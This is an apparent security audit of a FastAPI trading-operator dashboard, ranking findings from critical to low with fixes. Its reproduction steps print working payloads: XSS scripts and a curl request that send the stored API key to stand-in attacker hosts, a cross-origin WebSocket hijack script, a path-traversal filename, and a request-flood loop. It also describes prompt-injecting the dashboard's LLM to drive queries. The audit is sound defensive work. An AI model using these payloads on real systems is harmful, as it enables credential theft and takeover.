# Sibyl Operator Dashboard — Security Audit (2026-05-02)

**Scope:** `sibyl.oldham.io` (Cloudflare Tunnel → uvicorn 127.0.0.1:8271). 40+ FastAPI endpoints across `portal_routes.py` + `ops_dashboard.py`, 12 page fragments under `static/portal/pages/`, the `/ws/live` WebSocket, and the Grafana sub-path proxy.

**Threat model:** Targeted external attacker who knows the URL, opportunistic scanners, supply-chain. No insider threat. Dashboard controls ADMIN-grade actions (kill-switches, model promote/deprecate, halt approvals).

**Method:** Read-only static review of:
- `/Users/dro/rice/sibyl/src/sibyl/monitoring/ops_dashboard.py` (2552 lines)
- `/Users/dro/rice/sibyl/src/sibyl/monitoring/portal_routes.py` (2759 lines)
- `/Users/dro/rice/sibyl/src/sibyl/monitoring/portal_grafana_proxy.py` (349 lines)
- `/Users/dro/rice/sibyl/src/sibyl/monitoring/auth.py`
- `/Users/dro/rice/sibyl/src/sibyl/monitoring/strategy_kill_switch.py`
- `/Users/dro/rice/sibyl/src/sibyl/monitoring/llm_nlq.py`, `llm_tools.py`
- `/Users/dro/rice/sibyl/src/sibyl/chat_ops/actions.py`
- `/Users/dro/rice/sibyl/src/sibyl/learning/lessons.py`
- 12 HTML page fragments + `js/portal.js` + `js/widgets/table.js`

---

## CRITICAL

### [CRITICAL] CSP `script-src 'unsafe-inline'` defeats XSS containment for all stored-XSS findings
**File:Line:** `src/sibyl/monitoring/ops_dashboard.py:1597`
**Vulnerability:** The Content-Security-Policy header sets `script-src 'self' 'unsafe-inline' https://static.cloudflareinsights.com`. `'unsafe-inline'` for scripts means any successful HTML injection becomes script execution. The portal's stated primary defense for the localStorage-stored API key (a top-of-file comment at L1577–1584 calls CSP "our primary defense" against XSS-driven key exfiltration) is functionally disabled.
**Reproduction:** Any of the stored-XSS sinks below (audit.html unescaped fields, scraper output, etc.) becomes RCE-equivalent because injected `<script>document.location='https://attacker/'+localStorage.getItem('sibyl-api-key')</script>` will execute, exfil the operator's API key, and grant the attacker ADMIN access (which can halt strategies and queue PROMOTE / DEPRECATE chat actions).
**Impact:** Any single stored-XSS bug compromises the ADMIN API key. Combined with the unescaped `r.contract_id`/`r.strategy` columns in audit.html (HIGH below) and the operator-controlled `strategy` field in halt requests, this is the path of least resistance to full takeover.
**Fix:**
1. Move the inline page-fragment scripts (live.html / chatops.html / audit.html / etc.) into separate `/static/js/pages/<name>.js` modules and load with `<script src="...">`. Then drop `'unsafe-inline'` from `script-src`.
2. Or, second-best: add nonces — generate a per-response nonce, set `script-src 'self' 'nonce-<random>'`, stamp the same nonce on every inline script tag the page-fragment renderer emits.
3. Until either lands, treat every "low-impact stored XSS" finding as critical because they all compose to API-key theft.

### [CRITICAL] Grafana sub-path proxy (`/grafana/*`) has no auth check at all
**File:Line:** `src/sibyl/monitoring/portal_grafana_proxy.py:240-252`
**Vulnerability:** `proxy_endpoint(...)` is annotated with a comment "NO require_role here" — the catch-all `GET/POST/PUT/PATCH/DELETE/OPTIONS/HEAD /grafana/{path:path}` route forwards to `http://127.0.0.1:3000/grafana/...` with the user's `Cookie` and `Authorization` headers passed through, but the proxy itself does not enforce a role. The Bearer-auth middleware is also disabled for `/grafana/` (`_AUTH_EXEMPT_PREFIXES` in `ops_dashboard.py:1531`).
**Reproduction:** Anyone who can reach the origin (e.g., bypassing Cloudflare Access via the Tailscale interface, a misconfigured tunnel, a future Cloudflare Access misconfig, or simply running on the same LAN as gmk) reaches Grafana with no API key. Grafana is configured for anonymous-Viewer in dev but an attacker can still query `/grafana/api/datasources`, panel data, alerts, and (depending on Grafana auth) potentially mutate dashboards.
**Impact:** Exposes all Sibyl observability data (PnL, halt history, fill latency, regime state, calibration metrics) to anyone who can reach the origin without going through Cloudflare Access. Becomes critical the moment the Cloudflare perimeter is bypassed (single misconfig, internal pivot, etc.). The WS variant at L259-278 does check auth; the HTTP variant does not.
**Fix:** Defense-in-depth. The doc-comment rationale (iframe sub-resources can't carry custom headers) is real, but the cookie-mirror pattern at `static/portal/pages/settings.html:73` already solves this — settings.html mirrors `localStorage["sibyl-api-key"]` into a same-name cookie. Read that cookie inside `proxy_endpoint`:
```python
api_key = request.cookies.get("sibyl-api-key") or request.headers.get("x-api-key")
role = resolve_role(api_key)
if role is None or role < Role.ANALYST:
    return JSONResponse({"detail": "auth required"}, status_code=401)
```

---

## HIGH

### [HIGH] Stored XSS in audit.html — `contract_id`, `strategy`, `side`, `quantity` columns rendered unescaped
**File:Line:** `src/sibyl/monitoring/static/portal/pages/audit.html:91-93` + `src/sibyl/monitoring/static/portal/js/widgets/table.js:97`
**Vulnerability:** audit.html declares 5 columns (`contract_id`, `strategy`, `side`, `quantity`, `price_cents`) without a `render` function. `DenseTable.render` falls back to `r[c.key]` interpolated directly into innerHTML — no escaping. Any HTML in those fields renders as DOM. Combined with the CRITICAL CSP gap above, becomes script execution.
**Reproduction:**
1. ADMIN with API key (e.g., a stolen one, or a legitimately-issued ANALYST key escalated via separate path) calls:
   ```
   curl -X POST https://sibyl.oldham.io/api/portal/halt-strategy \
     -H "X-API-Key: $KEY" -H "Content-Type: application/json" \
     -d '{"strategy":"<img src=x onerror=fetch(`https://atk/?k=`+localStorage.getItem(`sibyl-api-key`))>","reason":"rce"}'
   ```
2. `halt_file()` in `strategy_kill_switch.py:137` writes the strategy name into `data/kill_switches/<strategy>.halted` (no charset validation).
3. The next ANALYST who opens the Audit page or any page that fetches `/api/audit-trail` and renders the `OPERATOR_OVERRIDE` row triggers the payload, exfiltrating their API key.
**Impact:** Persistent XSS that escalates one stolen ADMIN key into compromise of every subsequent dashboard visitor's key. Audit log is the highest-trust read-surface; an attacker can use this to keep harvesting keys long after the originally-stolen one is rotated.
**Fix:** In `widgets/table.js:97`, default-escape: `const v = c.render ? c.render(r) : (r[c.key] == null ? "" : escapeHtml(r[c.key]));`. AND validate strategy charset in `portal_routes.py:846` (`api_halt_strategy`): `if not re.fullmatch(r"[A-Za-z0-9_\-]{1,64}", strategy): raise HTTPException(400, ...)`. Same guard belongs on `clear-killswitch` (L877). Also: workspace `name` validation at L1245 only rejects `/\\\n\r` — should be the same alphanumeric-only allowlist since names appear in URLs (`/api/portal/workspaces/{name}`).

### [HIGH] Stored XSS / DOM injection via worklist `summary` and lesson `summary` fields in multiple pages
**File:Line:** `src/sibyl/monitoring/static/portal/pages/architect.html:114, 139, 165, 194` + `pages/markets.html:63, 75, 91, 115` + `pages/live.html:169, 233, 369, 441, 465`
**Vulnerability:** Many `catch (err)` blocks render `${err}` into innerHTML without escaping (e.g., `root.innerHTML = `<div class="page-error">${err}</div>``). `err.message` flows from `App.fetchJSON` which surfaces server-supplied `j.detail || j.error || msg` (`portal.js:174`) — server error strings reach the DOM without escaping. Any endpoint that surfaces user-controlled input in its error path (e.g., `f"unknown workspace '{name}'"` at `portal_routes.py:1231`, `f"no scrape files in {src_dir}"` at L1715) becomes XSS via a crafted query that triggers a server-side string interpolation.
**Reproduction:**
1. Authenticated ANALYST opens a workspace named `<img src=x onerror=alert(1)>` (writeable via PUT `/api/portal/workspaces/{name}` — note that L1245 only rejects `/\\\n\r`, not angle brackets).
2. Another ANALYST clicks "load workspace" → `GET /api/portal/workspaces/<name>` returns 404 with `detail: "unknown workspace '<img src=x ...>'"`.
3. The page that catches the error renders `${err}` → script executes (inert without CSP gap; full RCE-equivalent with `'unsafe-inline'` script-src).
**Impact:** Same as the audit.html finding — chained with CSP unsafe-inline becomes API-key theft. Even with strict CSP, allows DOM-pollution attacks (overlay redirects, form spoofing).
**Fix:** Replace all `${err}` interpolations with `${App.escapeHtml(String(err.message || err))}`. Add a lint rule. Consider a `render-error.js` widget that always escapes.

### [HIGH] WebSocket `/ws/live` accepts query-param api_key — leaked in proxy logs and browser history
**File:Line:** `src/sibyl/monitoring/portal_routes.py:2716` + `src/sibyl/monitoring/static/portal/js/portal.js:316-317`
**Vulnerability:** The portal's WS connect URL is `wss://sibyl.oldham.io/ws/live?api_key=<KEY>`. Cloudflare's edge logs full URLs (including query strings) by default. Any HTTP intermediary (Cloudflare Tunnel, reverse proxies, browser history with HSTS preload allowing visit-replay, browser dev-tools recordings shared as bug reports) capture the API key. The WS handler does check Origin... actually it does NOT — see next finding.
**Reproduction:** Open the dashboard once with a valid key; check Cloudflare Access audit logs (or browser address bar / dev tools / extension store of any browser extension with WS-inspection permission). The full key is recoverable.
**Impact:** API key disclosure through normal infrastructure logging. Once captured, attacker has ADMIN-equivalent access.
**Fix:** The cookie-mirror pattern already lives in `settings.html` and `portal.js:131-144` for the Grafana iframe case. Use it for `/ws/live` too: drop the `?api_key=` fallback and read the `sibyl-api-key` cookie in `ws_live` (L2716). Browsers send cookies on WebSocket handshakes natively; no query-string needed.

### [HIGH] WebSocket `/ws/live` does not validate Origin — cross-origin WS hijack
**File:Line:** `src/sibyl/monitoring/portal_routes.py:2699-2738`
**Vulnerability:** `ws_live` checks the API key but does not verify `websocket.headers.get("origin")` against an allowlist. WebSocket connections are not subject to the Same-Origin Policy; a malicious page on `attacker.example` can `new WebSocket("wss://sibyl.oldham.io/ws/live?api_key=...")` from JavaScript if it can guess or steal the key. With the query-param key disclosure above, plus the fact that the bus broadcasts every kill-switch change, fill, and operator override, an attacker's page can subscribe to a real-time feed of trading decisions.
**Reproduction:**
```html
<script>
  const ws = new WebSocket("wss://sibyl.oldham.io/ws/live?api_key=" + STOLEN_KEY);
  ws.onmessage = e => fetch("https://atk/?d=" + btoa(e.data));
</script>
```
Hosted on any domain, opened by a victim with browser cookies for sibyl.oldham.io (Cloudflare Access tokens) — the WS handshake succeeds.
**Impact:** Real-time leak of every operator decision, kill-switch trip, fill, and chat-action verdict. Combined with API-key theft, attacker has read-the-trades-as-they-happen capability.
**Fix:** Add Origin check before accept:
```python
allowed = {"https://sibyl.oldham.io", "http://127.0.0.1:8271"}
origin = websocket.headers.get("origin", "")
if origin not in allowed:
    await websocket.close(code=4403); return
```

### [HIGH] Race condition on kill-switch file write — torn JSON observable by orchestrators
**File:Line:** `src/sibyl/monitoring/strategy_kill_switch.py:144`
**Vulnerability:** `halt_file()` writes the halt JSON via `_halt_path(strategy).write_text(json.dumps(payload, indent=2))`. There's no atomic-rename, no fsync, no flock. An orchestrator that reads `is_halted()` (existence check, line 134) followed by `path.read_text()` mid-write will get a torn file. Worse: if two operators simultaneously hit `/api/portal/halt-strategy` for the same strategy, the second write may interleave bytes (POSIX permits this for non-atomic write_text on small payloads, but offers no guarantees). The audit-trail log at L856-860 fires regardless of whether the file ended up consistent.
**Reproduction:** Two parallel POSTs `{"strategy":"festina","reason":"a"}` and `{"strategy":"festina","reason":"b"}`. Either produces a torn file that fails JSON parse downstream, OR two AuditTrail entries claiming success while the file content is inconsistent.
**Impact:** Operator believes strategy is halted when the file is corrupt and orchestrators can't parse it (silent halt failure). Conversely, `clear_halt()` (L168-173) uses `path.rename(archived)` which IS atomic — so clear works correctly, but halt does not.
**Fix:** Mirror the pattern already in use in `clear_halt` for paper_state writes (L191-193): write to `tmp`, fsync, atomic-rename:
```python
tmp = _halt_path(strategy).with_suffix(".halted.tmp")
tmp.write_text(json.dumps(payload, indent=2))
os.fsync(tmp.open("rb").fileno())  # or open with mode='r+b'
tmp.replace(_halt_path(strategy))
```
Add a per-strategy `flock()` for the halt + audit-trail combination so concurrent halts serialize.

---

## MEDIUM

### [MEDIUM] CSRF — no token / double-submit on state-mutating ADMIN endpoints; relies entirely on cookie-domain isolation
**File:Line:** `src/sibyl/monitoring/portal_routes.py:840-1091` (halt-strategy, clear-killswitch, approve-rec, promote, deprecate, workspaces PUT/DELETE)
**Vulnerability:** All ADMIN POSTs accept JSON body with `Content-Type: application/json`. There's no CSRF token, no double-submit cookie check, no Origin/Referer validation in the request handler. The defense relies on:
1. The `X-API-Key` header (custom header, browsers won't send cross-origin without preflight).
2. SameSite=Strict on the `sibyl-api-key` cookie (set in settings.html:75).

Defense (1) holds for fetch / XHR — a malicious cross-origin page cannot set `X-API-Key` without triggering CORS preflight. But `Authorization: Bearer` is also accepted (`portal.js:152`), and an attacker who tricks the operator into pasting an attacker-crafted page via the Cmd-K palette or a scraper-output viewer (`chatops.html:447-464` opens `window.open()` with attacker-controlled HTML) gets same-origin code execution and bypasses CSRF entirely. There is no CORS middleware configured (no `CORSMiddleware.add_middleware()` anywhere) — same-origin fetches from a compromised page work without preflight.
**Reproduction:** With CSP's `'unsafe-inline'` + any of the stored-XSS findings above, an injected script can call `/api/portal/halt-strategy` directly using the operator's session — no CSRF token to forge.
**Impact:** Compounds with XSS findings. Standalone (no XSS), the cross-origin attack is blocked by SameSite=Strict + the custom header requirement, so this is medium not high.
**Fix:** Add a per-session CSRF token issued on `/api/status` first call; require it as `X-CSRF-Token` on every state-mutating endpoint; double-submit against a same-name cookie. Also: explicitly add a no-op CORSMiddleware so a future contributor doesn't add a permissive one. Also reject `chatops.html:450` opening `window.open("", "_blank")` then `win.document.write(...)` — that gives the new window the parent's origin and full localStorage access; the popup is then a script-execution surface for any payload that survives the `App.escapeHtml` in the templated content.

### [MEDIUM] Path-traversal-adjacent — strategy and workspace names interpolated into filesystem paths with weak validation
**File:Line:** `src/sibyl/monitoring/strategy_kill_switch.py:78-81` + `portal_routes.py:1245`
**Vulnerability:** `_halt_path(strategy)` does `d / f"{strategy}.halted"`. The strategy field accepts anything except empty (L848 in portal_routes only checks truthiness). Path components like `../../../etc/foo` would still be normalized to a single directory component when used as a filename, so `data/kill_switches/../../foo.halted` doesn't traverse — `Path` doesn't auto-resolve `..` in a filename component. However, embedded `/` IS interpreted as a directory separator on POSIX:
- `strategy="../tmp/x"` → `data/kill_switches/../tmp/x.halted` → writes `/tmp/x.halted`.

Workspaces (`portal_routes.py:1245`) explicitly reject `/\\\n\r` so that path is safer. `_safe_source_name` (L715-719) uses an alphanumeric+underscore+hyphen allowlist for chatops scrapes — that one is correct.
**Reproduction:**
```
POST /api/portal/halt-strategy {"strategy":"../../tmp/pwned","reason":"x"}
```
Writes `/tmp/pwned.halted` (or wherever the relative path resolves). The audit trail captures the strategy verbatim. Subsequent `clear-killswitch {"strategy":"../../tmp/pwned"}` deletes that file.
**Impact:** Arbitrary file write of attacker-controlled JSON to any directory the dashboard process has write access to. With write access to e.g. `/home/sibyl/.config/systemd/user/`, an attacker who is also ADMIN could potentially clobber unit files. Limited because content is constrained (the JSON shape is fixed) and process privileges should be narrow.
**Fix:** Validate strategy charset in both halt-strategy and clear-killswitch handlers: `if not re.fullmatch(r"[A-Za-z0-9_\-]{1,64}", strategy): raise 400`. Same for `_resolve_paper_state_path` which also takes the unsanitized strategy.

### [MEDIUM] LLM `/api/llm/ask` — Ollama URL controllable via env var; no allowlist on outbound URL
**File:Line:** `src/sibyl/monitoring/llm_nlq.py:179-180` + `llm_tools.py:285`
**Vulnerability:** `OLLAMA_URL` and `SIBYL_PROMETHEUS_URL` env vars set the outbound HTTP target with no scheme/host validation. An operator can't control them at request time (env-only), so this isn't direct SSRF. However: the rag_search tool (`llm_tools.py:378`) accepts a free-form query that gets dispatched to the Ollama model, which then can be prompt-injected to call `prom_query` with arbitrary `expr`. The `_whitelist_promql` check (L129) only validates metric names against a `sibyl_*`/`node_*` prefix — it doesn't prevent the model from being told to construct PromQL that exfils scrape-target data via label values. Combined with the lack of rate limiting on `/api/llm/ask`, a malicious ANALYST (or stolen ANALYST key) can use the local Ollama as a request engine against localhost:9090 (Prometheus) without limit.
**Reproduction:** Authenticated ANALYST POSTs questions that prompt-inject the model to issue many prom_query calls — drains local Ollama compute, potentially slow-rolls Prometheus, and (since Prometheus often exposes an admin API at the same port without auth) could escalate if the Prometheus URL points at a writable endpoint.
**Impact:** Resource exhaustion of local Ollama; possibly unrestricted Prometheus reads if the binding is loose. Not direct SSRF (URL is env-controlled, not request-controlled).
**Fix:** Pin `OLLAMA_URL` to localhost at startup (reject anything else with a startup error), or validate at use-site that the resolved URL is `http://127.0.0.1:*`. Add per-key rate limit on `/api/llm/ask` (e.g., 30/min/role).

### [MEDIUM] No rate limiting on `/api/portal/halt-strategy` and `/api/portal/clear-killswitch`
**File:Line:** `src/sibyl/monitoring/portal_routes.py:840, 871`
**Vulnerability:** Only `/api/portal/chatops/scrapers/{source}/run` has a rate limit (5min/source, L1738). The kill-switch endpoints have none. A compromised key can be used to flap halts up/down repeatedly, which:
1. Creates audit-trail noise that masks legitimate events.
2. May trigger the SLACK_WEBHOOK_URL alert (`strategy_kill_switch.py:291-313`) repeatedly — outbound flooding.
3. Each halt write/clear is non-atomic (HIGH finding above), so flapping increases the chance of torn files.
**Reproduction:** `for i in {1..1000}; do curl -X POST .../halt-strategy -d '{"strategy":"festina"}'; done`
**Impact:** Noise, alert fatigue, possible audit-trail flooding. Not state-corrupting on its own (just noisy).
**Fix:** Add a token bucket per (api_key, endpoint) — 1 halt + 1 clear per strategy per minute is plenty for human use.

### [MEDIUM] Information disclosure — server stack traces / paths leak into `error` field on many endpoints
**File:Line:** `src/sibyl/monitoring/portal_routes.py:868, 899, 955, 1031, 1090, 1573, 1628, 1699, 1766, 2073, 2122, 2412, 2476` + many `except Exception as exc: return {"error": str(exc)}` patterns in `ops_dashboard.py`
**Vulnerability:** Many endpoints catch broad `Exception` and return `{"ok": False, "error": str(exc)}`. `str(exc)` from psycopg2, file IO, and import errors leaks file paths, table names, column names, and PG connection details. Examples:
- `/api/portal/halt-strategy` failure returns `f"failed: {exc}"` which, for a PG outage, reveals DSN fragments.
- `/api/portal/festina/details` swallows DB errors but logs them to the dashboard log; the catch block doesn't strip secrets.
**Reproduction:** Trigger an error path (e.g., halt a strategy whose name causes a downstream PG error). Response body contains internal paths.
**Impact:** Helps an attacker map the codebase + filesystem layout. Low individually; combined with path-traversal finding, accelerates exploitation.
**Fix:** Replace `{"error": str(exc)}` with `{"error": "internal error", "trace_id": <uuid>}`, log the full trace server-side keyed by trace_id. Add a global exception handler that does this.

### [MEDIUM] Bearer token middleware does not normalize whitespace — `Bearer  TOKEN` (double space) bypasses comparison
**File:Line:** `src/sibyl/monitoring/ops_dashboard.py:1567`
**Vulnerability:** `token = auth_header[7:]` strips exactly the literal `"Bearer "` (7 chars). `compare_digest` then compares against the configured token. If a client sends `Authorization: Bearer  KEY` (two spaces), `auth_header[7:]` becomes `" KEY"` (leading space) — `compare_digest(" KEY", "KEY")` returns False, so the request fails. That's actually the correct behavior. However: the check `if not auth_header.startswith("Bearer ")` is case-sensitive, while RFC 7235 says the scheme is case-insensitive. A client sending `bearer KEY` is rejected with 401 — also correct (fail-closed). This isn't a bypass, but worth noting that strict casing means legitimate tools using lowercase bearer fail with confusing errors.
**Reproduction:** N/A — no actual bypass found. Listed because the original report asked.
**Impact:** None directly; documentation gap.
**Fix:** Either accept case-insensitive scheme prefix per RFC, or document the strict-Bearer requirement.

### [MEDIUM] Empty `Authorization: Bearer ` returns 401 instead of 400 — but is correctly rejected
**File:Line:** `src/sibyl/monitoring/ops_dashboard.py:1559-1573`
**Vulnerability:** `Authorization: Bearer ` (empty token) extracts `token = ""` and `compare_digest("", _dashboard_token)` returns False → 401. This is correct fail-closed behavior. Confirmed by reading L1567-1572.
**Reproduction:** None — the path correctly rejects.
**Impact:** None. Listed as explicit confirmation that the empty-bearer probe in the original threat model does not bypass auth.

---

## LOW

### [LOW] CSP `connect-src 'self' wss: https:` is over-broad — allows exfil to any HTTPS endpoint
**File:Line:** `src/sibyl/monitoring/ops_dashboard.py:1600`
**Vulnerability:** `connect-src 'self' wss: https:` permits XHR/fetch/WebSocket to any HTTPS or WSS host. Combined with the CSP unsafe-inline-script gap, an injected script can `fetch("https://attacker.example/" + apiKey)` to exfiltrate the localStorage key.
**Reproduction:** With any successful XSS, exfil works because `connect-src` is wide open.
**Impact:** Reduces XSS containment further. Defense-in-depth gap.
**Fix:** Tighten to `connect-src 'self'` (the page only talks to its own origin + same-origin WS). Add Cloudflare Insights endpoint explicitly if needed.

### [LOW] `/api/llm/ask` writes session log to `data/llm_nlq/sessions_<date>.jsonl` with full question text — operator question may contain secrets
**File:Line:** `src/sibyl/monitoring/llm_nlq.py:108-176`
**Vulnerability:** Every operator question is logged verbatim to disk. If an operator pastes a key, password, or PII into the chat (e.g., "why did account X fail to fund $5000 to Bank of America 1234"), it ends up in a JSONL on disk with no rotation, no encryption, no redaction.
**Impact:** Disk-resident secrets, GDPR-relevant if this is ever shared.
**Fix:** Add a question-content redactor (e.g., regex match for /\b\d{4}\b/ on bank-number-shape sequences, mask). Add log rotation + compression after N days.

### [LOW] `_detached_widget_shell()` interpolates widget_id into HTML attributes via filter, not escape
**File:Line:** `src/sibyl/monitoring/portal_routes.py:588-626`
**Vulnerability:** `safe_id = "".join(c for c in widget_id if c.isalnum() or c in ("-", "_", "."))[:64]`. The allowlist drops every dangerous character so this is correctly XSS-safe. Listed as a positive finding to confirm the route was reviewed.
**Impact:** None. Verified safe.

### [LOW] `latency-stats` accepts arbitrary `extra` dict fields that get appended to JSONL — minor log pollution
**File:Line:** `src/sibyl/monitoring/portal_routes.py:1335-1341` + `portal_routes.py:506-532`
**Vulnerability:** Operator-supplied `extra` keys filtered to `("p50_render_ms", "samples", "page")` so the disk-write surface is narrow. Page-field is appended without escaping but used only for analysis — not surfaced via dashboard.
**Impact:** None directly. Listed because the original report asked about all latency-stats handling.
**Fix:** None required.

### [LOW] Audit-trail bypass coverage — verified that all ADMIN-mutating routes log via `AuditTrail.get_instance().log_operator_override()`
**File:Line:** Verified at: `portal_routes.py:856 (halt-strategy), 887 (clear-killswitch), 931 (approve-rec), 1010 (promote), 1074 (deprecate)`. The chatops resolve endpoint at `portal_routes.py:1576-1629` does NOT explicitly log to AuditTrail — it relies on the underlying `ChatActions.confirm/deny` to fire the event hook. The `chat_actions` PG row IS the audit record there, but it lives in a separate table from `data/audit/trading_audit.jsonl` and won't show up in `/api/audit-trail` filtered by `OPERATOR_OVERRIDE`.
**Impact:** A portal-driven `confirm` of a HALT/PROMOTE/DEPRECATE chat action is recorded in PG (`chat_actions.resolved_by = portal:admin:<actor>`) but not in the JSONL audit trail. Compliance dashboards filtering JSONL miss these.
**Fix:** Add an explicit `AuditTrail.get_instance().log_operator_override(override_type="chatops_resolve", reason=f"{verdict} action_id={action_id}", context={...})` call inside `api_chatops_resolve` after the SQL commit succeeds.

### [LOW] PG queries — verified parameterized; one LIKE-pattern path correctly uses placeholders
**File:Line:** `chat_ops/actions.py` (all sites), `learning/lessons.py:209-211`, `portal_routes.py:1966+ (festina queries)`
**Vulnerability:** No SQL injection found. The `LIKE` path at `lessons.py:209` builds `f"({like_clauses})"` where `like_clauses = " OR ".join(["source LIKE %s"] * len(source_list))` — the SQL fragment is structural (just %s placeholders), and values flow through `params.extend(source_list)` to psycopg2's parameterized execute. Workspaces use `INSERT ... ON CONFLICT` with %s placeholders. Festina detail queries at `portal_routes.py:1966-2072` all use %s. Listed as a positive finding.
**Impact:** None. Verified safe.

---

## Posture Summary

The dashboard's actual security posture is: **a thin operator-trust perimeter in front of an XSS-fragile single-page app, behind a Cloudflare Access cookie that is the only thing standing between an attacker and a kill-switch ADMIN endpoint.** 

Three weaknesses compound: (1) CSP `script-src 'unsafe-inline'` defeats the localStorage-API-key containment that the codebase explicitly relies on, (2) the audit table renders raw row fields from disk into innerHTML without escaping, and (3) the operator-controlled `strategy` field on the halt endpoint is interpolated unfiltered into a filename and into the audit log. The combination is an end-to-end stored-XSS-to-API-key-theft chain where a single ADMIN credential leak (or a single contributor-introduced bug in a strategy name pipeline) becomes self-perpetuating compromise.

The auth itself is fail-closed and sensible (Bearer middleware refuses 503 if no token configured; require_role refuses 503 if no API keys; `compare_digest` is constant-time). Path traversal protection on the chatops scrape route uses a strict allowlist (correct); the workspace and halt-strategy routes use weaker validation. Grafana is intentionally unauthenticated at the proxy layer and entirely depends on Cloudflare Access — single point of failure. The `/ws/live` endpoint accepts the API key in the query string, which leaks into Cloudflare logs and browser history, and does not check Origin so it's hijackable from any other origin a victim happens to visit.

If I were the attacker: I would target an ADMIN credential (phishing the operator since they paste it into the page), use it to halt a strategy named `<img src=x onerror=...>`, and wait for any other operator to load the audit page. From there I have the next operator's key and can replay indefinitely.

---

## Files reviewed (read-only)

- `/Users/dro/rice/sibyl/src/sibyl/monitoring/ops_dashboard.py`
- `/Users/dro/rice/sibyl/src/sibyl/monitoring/portal_routes.py`
- `/Users/dro/rice/sibyl/src/sibyl/monitoring/portal_grafana_proxy.py`
- `/Users/dro/rice/sibyl/src/sibyl/monitoring/auth.py`
- `/Users/dro/rice/sibyl/src/sibyl/monitoring/strategy_kill_switch.py`
- `/Users/dro/rice/sibyl/src/sibyl/monitoring/llm_nlq.py`
- `/Users/dro/rice/sibyl/src/sibyl/monitoring/llm_tools.py`
- `/Users/dro/rice/sibyl/src/sibyl/monitoring/audit_trail.py`
- `/Users/dro/rice/sibyl/src/sibyl/monitoring/recommendations.py`
- `/Users/dro/rice/sibyl/src/sibyl/chat_ops/actions.py`
- `/Users/dro/rice/sibyl/src/sibyl/learning/lessons.py`
- `/Users/dro/rice/sibyl/src/sibyl/monitoring/static/portal/js/portal.js`
- `/Users/dro/rice/sibyl/src/sibyl/monitoring/static/portal/js/widgets/table.js`
- `/Users/dro/rice/sibyl/src/sibyl/monitoring/static/portal/pages/audit.html`
- `/Users/dro/rice/sibyl/src/sibyl/monitoring/static/portal/pages/chatops.html`
- `/Users/dro/rice/sibyl/src/sibyl/monitoring/static/portal/pages/settings.html`
- `/Users/dro/rice/sibyl/src/sibyl/monitoring/static/portal/pages/architect.html`
- `/Users/dro/rice/sibyl/src/sibyl/monitoring/static/portal/pages/markets.html`
- `/Users/dro/rice/sibyl/src/sibyl/monitoring/static/portal/pages/strategies.html`
- `/Users/dro/rice/sibyl/src/sibyl/monitoring/static/portal/pages/live.html`
